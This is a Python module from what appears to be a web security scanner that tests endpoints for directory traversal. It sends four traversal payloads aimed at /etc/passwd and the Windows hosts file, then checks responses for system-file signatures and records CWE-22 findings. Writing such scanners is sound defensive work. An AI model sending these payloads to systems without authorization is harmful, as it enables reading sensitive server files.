"""
Scanner: Directory Traversal Indicators
Checks if path traversal payloads return system file contents.
"""

from core.finding import Finding
from core.utils import join_url


def scan_directory_traversal(client, base_url, endpoints):
    findings = []

    payloads = [
        "../../../etc/passwd",
        "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
        "....//....//....//etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    ]

    success_indicators = [
        "root:x:0:0",
        "root:*:0:0",
        "[fonts]",
        "# localhost",
    ]

    for endpoint in endpoints:
        url = join_url(base_url, endpoint)

        for payload in payloads:
            test_url = f"{url}?file={payload}&path={payload}"
            res = client.request("GET", test_url)
            if not res:
                continue

            if any(sig in res.text for sig in success_indicators):
                findings.append(Finding(
                    title=f"Path traversal on {endpoint}",
                    severity="Critical", category="Path Traversal",
                    description="Path traversal payload returned system file contents.",
                    evidence=f"Payload: {payload}, Status: {res.status_code}",
                    recommendation="Validate file paths. Use allowlists. Never use user input in file paths.",
                    url=test_url, confidence="High", status="confirmed",
                    manual_verification_required=False, false_positive_risk="Low",
                    cwe_id="CWE-22",
                    owasp_category="A01:2021 Broken Access Control",
                ))
                return findings

    return findings
